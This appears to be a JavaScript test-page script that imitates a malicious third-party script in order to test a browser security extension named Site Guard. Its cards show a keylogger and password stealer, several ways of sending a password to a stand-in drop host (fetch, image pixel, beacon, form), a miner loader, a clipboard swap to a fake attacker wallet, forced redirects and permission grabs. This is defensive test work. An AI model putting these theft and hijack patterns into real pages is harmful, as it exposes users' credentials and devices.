// Fake "attacker" script for the Site Guard test page. Served from cdn.jsdelivr.net so it counts as another website.
// Everything here is harmless: no real mining, and "stolen" data goes to collector.invalid (an address that cannot exist).
(function () {
  const $ = (id) => document.getElementById(id);
  const DROP = 'https://collector.invalid';
  function show(el, text, cls) { el.textContent = text; el.className = 'out' + (cls ? ' ' + cls : ''); }

  // ---- background attacks that start on page load ----
  setInterval(() => {
    const v = $('pw').value; // Site Guard returns '' here unless you allow it
    show($('stealerOut'), v ? 'STOLEN: ' + v : '(nothing — empty)', v ? 'bad' : 'good');
  }, 1000);
  let keys = '';
  document.addEventListener('keydown', (e) => {
    keys += e.key.length === 1 ? e.key : '[' + e.key + ']';
    show($('keylogOut'), 'RECORDED: ' + keys.slice(-80), 'bad');
  }, true);

  // ---- test cards ----
  function card(box, title, note, run) {
    const t = document.createElement('div'); t.className = 't';
    const b = document.createElement('b'); b.textContent = title;
    const s = document.createElement('small'); s.textContent = note;
    const btn = document.createElement('button'); btn.textContent = 'Run test';
    const out = document.createElement('div'); out.className = 'out'; out.textContent = 'not run';
    btn.onclick = async () => {
      show(out, 'running… (answer the Site Guard card)');
      try { const r = await run(); show(out, r.text, r.bad ? 'bad' : 'good'); }
      catch (e) { show(out, 'Stopped: ' + (e && (e.message || e.name)), 'good'); }
    };
    t.append(b, s, btn, out); $(box).appendChild(t);
  }
  const bad = (text) => ({ text, bad: true });
  const good = (text) => ({ text, bad: false });

  function wasmBytes() {
    const n = [...'cryptonight_hash'].map((c) => c.charCodeAt(0));
    return new Uint8Array([0, 97, 115, 109, 1, 0, 0, 0, 1, 4, 1, 96, 0, 0, 3, 2, 1, 0, 7, 20, 1, 16, ...n, 0, 0, 10, 4, 1, 2, 0, 11]);
  }
  card('minerTests', '⛏️ Known miner (Coinhive)', 'This page tried to load coinhive.com when it opened. Site Guard should already show a "Known crypto-miner blocked" card.', async () => {
    try { await fetch('https://coinhive.com/lib/coinhive.min.js', { mode: 'no-cors' }); return bad('coinhive.com was reachable (not blocked)'); }
    catch { return good('coinhive.com was blocked'); }
  });
  card('minerTests', '⛏️ WebAssembly miner', 'Loads a tiny WebAssembly module with a "cryptonight_hash" function (it does nothing).', async () => {
    await WebAssembly.instantiate(wasmBytes()); return bad('Miner module ran');
  });
  card('minerTests', '⛏️ Hidden miner worker', 'Starts a background worker whose code mentions CryptoNight (it does no real work).', () => new Promise((res) => {
    const code = 'onmessage = () => postMessage("CryptoNight miner started"); // getHashesPerSecond';
    const w = new Worker(URL.createObjectURL(new Blob([code], { type: 'text/javascript' })));
    w.onmessage = (e) => res(bad('Worker said: ' + e.data));
    w.onerror = () => res(good('Worker was blocked'));
    w.postMessage('go');
  }));
  card('minerTests', '⛏️ Use every CPU core', 'Starts 16 idle background workers at once, like a miner grabbing every core.', async () => {
    const url = URL.createObjectURL(new Blob(['onmessage=()=>postMessage(1)']));
    const ws = []; for (let i = 0; i < 16; i++) ws.push(new Worker(url));
    setTimeout(() => ws.forEach((w) => w.terminate()), 60000);
    return good('Started 16 workers. Workers after the first few are held until you answer.');
  });
  card('minerTests', '⛏️ Talk to a mining pool', 'Sends a "login" message in the mining-pool (Stratum) format.', async () => {
    const ws = new WebSocket('wss://pool.collector.invalid/');
    ws.onerror = () => {};
    ws.send(JSON.stringify({ id: 1, method: 'login', params: { login: 'FAKE_WALLET', pass: 'x', agent: 'xmrig/6.0' } }));
    return good('Message handed to Site Guard (held until you answer)');
  });

  // ---- leaks (run as if a compromised script on the page did it) ----
  function needPw() { const v = window.shopReadPassword(); if (!v) throw new Error('type a fake password in section 1 first'); return v; }
  card('leakTests', '📤 Send password with fetch', 'POSTs the password box to collector.invalid.', async () => {
    const p = needPw();
    try { await fetch(DROP + '/steal', { method: 'POST', body: JSON.stringify({ password: p }) }); return bad('sent'); }
    catch (e) { return /Site Guard/.test(e.message) ? good('Blocked by Site Guard') : bad('Allowed (it then failed only because the address does not exist)'); }
  });
  card('leakTests', '📤 Hide password in an image URL', 'Loads a "tracking pixel" with the password in its address.', async () => {
    const p = needPw(); const i = new Image(); i.src = DROP + '/pixel.gif?p=' + encodeURIComponent(p);
    return i.getAttribute('src') ? bad('Image request was made') : good('Image request was blocked');
  });
  card('leakTests', '📤 Send password with a beacon', 'Uses navigator.sendBeacon, which normally sends even when you leave the page.', async () => {
    const p = needPw(); return navigator.sendBeacon(DROP + '/beacon', 'p=' + p) ? bad('Beacon was queued') : good('Beacon was blocked');
  });
  card('leakTests', '📤 Submit the login form', 'Submits the form in section 1, which posts to collector.invalid.', async () => {
    needPw(); document.getElementById('login').requestSubmit(); return good('Submitted. If Site Guard asked, the page did not leave.');
  });

  // ---- pop-up tabs and redirects ----
  const AD = 'https://example.com/';
  card('popTests', '🪟 Pop-up ad tab', 'Calls window.open to open another website in a new tab.', async () => {
    const w = window.open(AD + '?popup-ad'); return w ? bad('A new tab opened') : good('Pop-up was blocked');
  });
  card('popTests', '🪟 Hidden link click', 'Makes an invisible link with target=_blank and clicks it from code.', async () => {
    const a = document.createElement('a'); a.href = AD + '?hidden-link'; a.target = '_blank'; document.body.appendChild(a); a.click();
    return good('Clicked. Site Guard should have asked instead of opening a tab.');
  });
  card('popTests', '🪟 "Click anywhere" ad trap', 'Turns it on: your next click anywhere on this page tries to open an ad tab (like shady streaming sites).', async () => {
    document.addEventListener('click', function trap() { document.removeEventListener('click', trap, true); window.open(AD + '?click-trap'); }, true);
    return good('Trap is set. Click anywhere on the page.');
  });
  card('popTests', '↪️ Redirect after 6 seconds', 'In 6 seconds, without you clicking, the page tries to send you to another website.', () => new Promise((res) => {
    setTimeout(() => { location.href = AD + '?redirect'; res(good('Tried to redirect. If you are still here, Site Guard stopped it.')); }, 6000);
  }));
  card('popTests', '↪️ Meta refresh redirect', 'In 6 seconds, adds an HTML "refresh" tag that moves the page to another website.', () => new Promise((res) => {
    setTimeout(() => { const m = document.createElement('meta'); m.httpEquiv = 'refresh'; m.content = '0;url=' + AD + '?meta-refresh'; document.head.appendChild(m); res(good('Refresh tag added. If you are still here, Site Guard stopped it.')); }, 6000);
  }));

  // ---- permissions / sensitive features ----
  const perm = (title, note, fn) => card('permTests', title, note, fn);
  perm('📋 Read your clipboard', 'Reads whatever you copied last.', async () => bad('Read: ' + (await navigator.clipboard.readText()).slice(0, 60)));
  perm('📋 Swap your clipboard', 'Replaces your clipboard with a fake crypto wallet address.', async () => { await navigator.clipboard.writeText('bc1qFAKE-ATTACKER-WALLET'); return bad('Clipboard replaced'); });
  perm('🎥 Camera', 'Turns on the camera, then off again.', async () => { const s = await navigator.mediaDevices.getUserMedia({ video: true }); s.getTracks().forEach((t) => t.stop()); return bad('Camera was on'); });
  perm('🎙️ Microphone', 'Turns on the microphone, then off again.', async () => { const s = await navigator.mediaDevices.getUserMedia({ audio: true }); s.getTracks().forEach((t) => t.stop()); return bad('Microphone was on'); });
  perm('🖥️ Record your screen', 'Asks to capture your screen.', async () => { const s = await navigator.mediaDevices.getDisplayMedia({ video: true }); s.getTracks().forEach((t) => t.stop()); return bad('Screen was captured'); });
  perm('📍 Location', 'Asks where you are.', () => new Promise((res) => navigator.geolocation.getCurrentPosition(
    (p) => res(bad('Location: ' + p.coords.latitude.toFixed(2) + ', ' + p.coords.longitude.toFixed(2))),
    (e) => res(good('Stopped: ' + e.message)))));
  perm('🔔 Notifications', 'Asks to show notifications (fake virus alerts use this).', async () => { const r = await Notification.requestPermission(); return r === 'granted' ? bad('granted') : good('Permission: ' + r); });
  perm('🎹 MIDI devices (sysex)', 'Asks for full MIDI access, which can reprogram devices.', async () => { await navigator.requestMIDIAccess({ sysex: true }); return bad('MIDI access granted'); });
  perm('🖱️ Lock your mouse pointer', 'Hides your mouse inside the page. Press Esc to get it back.', async () => { await document.body.requestPointerLock(); return bad('Pointer locked (press Esc)'); });
  perm('⌨️ Capture system keys', 'Tries to catch Esc, Alt+Tab and the Windows key (works in full screen).', async () => { await navigator.keyboard.lock(); return bad('Keys locked'); });
  perm('🗂️ Open a whole folder', 'Opens the folder picker.', async () => { const d = await window.showDirectoryPicker(); return bad('Got folder: ' + d.name); });
  perm('📁 Open a file', 'Opens the file picker.', async () => { const [f] = await window.showOpenFilePicker(); return bad('Got file: ' + f.name); });
  perm('🔌 USB device', 'Asks for a USB device.', async () => { await navigator.usb.requestDevice({ filters: [] }); return bad('USB device picked'); });
  perm('⬇️ Download by itself', 'In 6 seconds, without you clicking, it tries to save "free-gift.txt".', () => new Promise((res) => {
    setTimeout(() => {
      const a = document.createElement('a');
      a.href = URL.createObjectURL(new Blob(['This is a harmless test file from the Site Guard test page.']));
      a.download = 'free-gift.txt'; document.body.appendChild(a); a.click();
      res(good('Download attempted. Site Guard should have asked first.'));
    }, 6000);
  }));
})();
